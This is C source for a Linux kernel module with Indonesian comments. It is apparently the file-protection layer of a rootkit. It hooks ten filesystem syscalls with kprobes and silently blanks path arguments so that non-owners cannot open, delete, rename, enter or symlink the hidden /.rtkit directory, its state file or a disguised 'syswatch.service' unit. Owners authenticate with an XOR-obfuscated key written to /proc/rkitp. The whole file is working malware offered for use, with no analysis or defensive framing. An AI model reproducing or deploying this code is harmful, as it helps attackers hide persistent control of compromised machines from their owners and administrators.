/*
 * protect.c - Lapis2 kernel legacy4.18 (mesin rakan) +4-lapis anti celah cd/traversal
 *
 * Auth: tulis "key <hex32>" ke /proc/rkitp -> tandai PID + rantai parent.
 * Kunci ter-XOR (mask0xA5+i*13) - tak plaintext di strings.
 *
 * Proteksi utk non-owner:
 *  1. path absolut: /.rtkit, /var/lib/rkit/state, syswatch.service
 *  2. jebak traversal: path berisi ".." DAN ".rtkit"
 *  3. pwd-check: CWD di dalam /.rtkit -> semua operasi diblokir
 *  4. chdir: tolak cd ke dalam /.rtkit tanpa key
 *  5. symlink: tolak target menyebut ".rtkit"
 * Mekanisme: kprobe __x64_sys_* (argumen via pt_regs utk kernel >=4.17)
 * -> ubah argumen path jadi string kosong -> syscall gagal (stealth).
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/string.h>
#include <linux/errno.h>
#include <linux/slab.h>
#include <linux/sched.h>
#include <linux/uaccess.h>
#include <linux/kprobes.h>
#include <linux/namei.h>
#include <linux/dcache.h>
#include <linux/jiffies.h>
#include <linux/proc_fs.h>
#include <linux/fs_struct.h>

#include "l4x.h"

#define P3_AUTH_MAX 8

static unsigned long p3_keyh;
static struct proc_dir_entry *p3_rproc;
static struct dentry *p3_rtd;
static const char *p3_pfx[] = {
	"/.rtkit",
	"/var/lib/rkit/state",
	"/etc/systemd/system/syswatch.service",
	NULL
};
static struct {
	pid_t pid;
	unsigned long exp;
} g_auth[P3_AUTH_MAX];

static int p3_prot(const char *pn)
{
	int i;

	if (!pn || !pn[0])
		return 0;
	for (i = 0; p3_pfx[i]; i++) {
		int n = (int)strlen(p3_pfx[i]);
		if (!strncmp(pn, p3_pfx[i], n) &&
		    (pn[n] == '\0' || pn[n] == '/' || pn[n] == '.'))
			return 1;
	}
	if (strstr(pn, ".rtkit"))
		return 1;
	return 0;
}

static unsigned long p3_fnv(const unsigned char *b, int n)
{
	unsigned long h = 1469598103934665603UL;
	int i;

	for (i = 0; i < n; i++) {
		h ^= b[i];
		h *= 1099511628211UL;
	}
	return h;
}

static void p3_auth_add(pid_t p)
{
	int i, old = 0;

	for (i = 0; i < P3_AUTH_MAX; i++) {
		if (g_auth[i].pid == p) {
			g_auth[i].exp = jiffies + 60UL * 60 * HZ;
			return;
		}
		if (time_before(g_auth[i].exp, g_auth[old].exp))
			old = i;
	}
	for (i = 0; i < P3_AUTH_MAX; i++) {
		if (!g_auth[i].pid || time_after(jiffies, g_auth[i].exp)) {
			old = i;
			break;
		}
	}
	g_auth[old].pid = p;
	g_auth[old].exp = jiffies + 60UL * 60 * HZ;
}

static int p3_pid_authed(pid_t tgid)
{
	int i;

	for (i = 0; i < P3_AUTH_MAX; i++)
		if (g_auth[i].pid == tgid && time_before(jiffies, g_auth[i].exp))
			return 1;
	return 0;
}

static int p3_owner(void)
{
	struct task_struct *t = current;
	int hops = 0;

	if (!t)
		return 0;
	while (t && hops++ < 40) {
		if (p3_pid_authed(t->tgid))
			return 1;
		if (t->pid <= 1)
			break;
		t = t->real_parent;
	}
	return 0;
}

static int p3_is_ancestor(struct dentry *anc, struct dentry *d)
{
	struct dentry *p;

	if (!anc || !d)
		return 0;
	for (p = d; p; p = p->d_parent) {
		if (p == anc)
			return 1;
		if (p == p->d_parent)
			break;
	}
	return 0;
}

static int p3_pwd_in(void)
{
	if (!p3_rtd || !current->fs)
		return 0;
	return p3_is_ancestor(p3_rtd, current->fs->pwd.dentry);
}

static int p3_auth_cmd(const char *arg)
{
	unsigned char pt[16];
	int j, half = 0, cnt = 0;
	unsigned char hi = 0;

	for (j = 0; j < 32 && arg[j]; j++) {
		unsigned char c = (unsigned char)arg[j], v;

		if (c >= '0' && c <= '9')
			v = c - '0';
		else if (c >= 'a' && c <= 'f')
			v = c - 'a' + 10;
		else if (c >= 'A' && c <= 'F')
			v = c - 'A' + 10;
		else {
			cnt = -1;
			break;
		}
		if (!half) {
			hi = (unsigned char)(v << 4);
			half = 1;
		} else {
			pt[cnt++] = (unsigned char)(hi | v);
			half = 0;
		}
	}
	if (cnt == 16 && p3_fnv(pt, 16) == p3_keyh) {
		p3_auth_add(current->tgid);
		return 0;
	}
	return -EPERM;
}

static ssize_t p3_proc_write(struct file *f, const char __user *ub,
			     size_t cnt, loff_t *p)
{
	char b[64];
	size_t n = cnt < 63 ? cnt : 63;

	(void)f;
	(void)p;
	if (copy_from_user(b, ub, n))
		return -EFAULT;
	b[n] = '\0';
	if (n && b[n - 1] == '\n')
		b[--n] = '\0';
	if (!strncmp(b, "key ", 4)) {
		if (p3_auth_cmd(b + 4))
			return -EPERM;
		return (ssize_t)cnt;
	}
	return -EINVAL;
}

static const struct file_operations p3_fops = {
	.owner = THIS_MODULE,
	.write = p3_proc_write,
};

static void p3_scan(struct pt_regs *sr, int off)
{
	unsigned long pv = 0;
	char b[256];

	if (!sr)
		return;
	if (p3_pwd_in() && !p3_owner()) {
		if (off == 0)
			sr->di = (unsigned long)"";
		return;
	}
	switch (off) {
	case 0: pv = sr->di; break;
	case 1: pv = sr->si; break;
	case 2: pv = sr->dx; break;
	case 3: pv = sr->r10; break;
	default: return;
	}
	if (!pv)
		return;
	if (strncpy_from_user(b, (const void __user *)pv, sizeof(b)) <= 0)
		return;
	b[sizeof(b) - 1] = '\0';
	if (!p3_prot(b) || p3_owner())
		return;
	switch (off) {
	case 0: sr->di = (unsigned long)""; break;
	case 1: sr->si = (unsigned long)""; break;
	case 2: sr->dx = (unsigned long)""; break;
	case 3: sr->r10 = (unsigned long)""; break;
	}
}

static int p3_pre(struct kprobe *kp, struct pt_regs *regs)
{
	struct pt_regs *sr = (struct pt_regs *)regs->di;
	const char *sym = kp->symbol_name;

	if (!sr || !sym)
		return 0;
	if (!strcmp(sym, "__x64_sys_unlink"))
		p3_scan(sr, 0);
	else if (!strcmp(sym, "__x64_sys_unlinkat"))
		p3_scan(sr, 1);
	else if (!strcmp(sym, "__x64_sys_rename")) {
		p3_scan(sr, 0);
		p3_scan(sr, 1);
	} else if (!strcmp(sym, "__x64_sys_renameat2")) {
		p3_scan(sr, 1);
		p3_scan(sr, 3);
	} else if (!strcmp(sym, "__x64_sys_truncate"))
		p3_scan(sr, 0);
	else if (!strcmp(sym, "__x64_sys_open"))
		p3_scan(sr, 0);
	else if (!strcmp(sym, "__x64_sys_openat"))
		p3_scan(sr, 1);
	else if (!strcmp(sym, "__x64_sys_chdir"))
		p3_scan(sr, 0);
	else if (!strcmp(sym, "__x64_sys_symlink"))
		p3_scan(sr, 0);
	else if (!strcmp(sym, "__x64_sys_symlinkat"))
		p3_scan(sr, 0); /* target = arg0 di symlinkat(target, newdirfd, linkpath) */
	return 0;
}

static struct kprobe kp_prot[10];
static const char *p3_syms[10] = {
	"__x64_sys_unlink", "__x64_sys_unlinkat",
	"__x64_sys_rename", "__x64_sys_renameat2",
	"__x64_sys_truncate", "__x64_sys_open", "__x64_sys_openat",
	"__x64_sys_chdir", "__x64_sys_symlink", "__x64_sys_symlinkat"
};

int p3_init(void)
{
	struct path rp;
	int i, got = 0;

	{
		static const unsigned char kx[16] = {
			0x48,0x0f,0x92,0xee,0xed,0x5a,0xf3,0x7f,
			0xa4,0xa0,0x48,0x4c,0xf0,0xf4,0x28,0x30
		};
		unsigned char pt[16];

		for (i = 0; i < 16; i++)
			pt[i] = (unsigned char)(kx[i] ^ (0xA5 + i * 13));
		p3_keyh = p3_fnv(pt, 16);
	}
	if (kern_path("/.rtkit", 0, &rp) == 0) {
		p3_rtd = dget(rp.dentry);
		path_put(&rp);
	}
	p3_rproc = proc_create("rkitp", 0200, NULL, &p3_fops);
	if (!p3_rproc)
		pr_warn("p3: /proc/rkitp gagal dibuat\n");
	for (i = 0; i < 10; i++) {
		memset(&kp_prot[i], 0, sizeof(kp_prot[i]));
		kp_prot[i].symbol_name = p3_syms[i];
		kp_prot[i].pre_handler = p3_pre;
		if (register_kprobe(&kp_prot[i]) == 0)
			got++;
	}
	if (got != 10)
		pr_warn("p3: protect sebagian (%d/10 syscall)\n", got);
	else
		pr_info("p3: protect aktif -10 syscall (4-lapis)\n");
	return got ? 0 : -ENOENT;
}

void p3_exit(void)
{
	int i;

	if (p3_rproc) {
		proc_remove(p3_rproc);
		p3_rproc = NULL;
	}
	for (i = 0; i < 10; i++)
		unregister_kprobe(&kp_prot[i]);
	if (p3_rtd) {
		dput(p3_rtd);
		p3_rtd = NULL;
	}
}
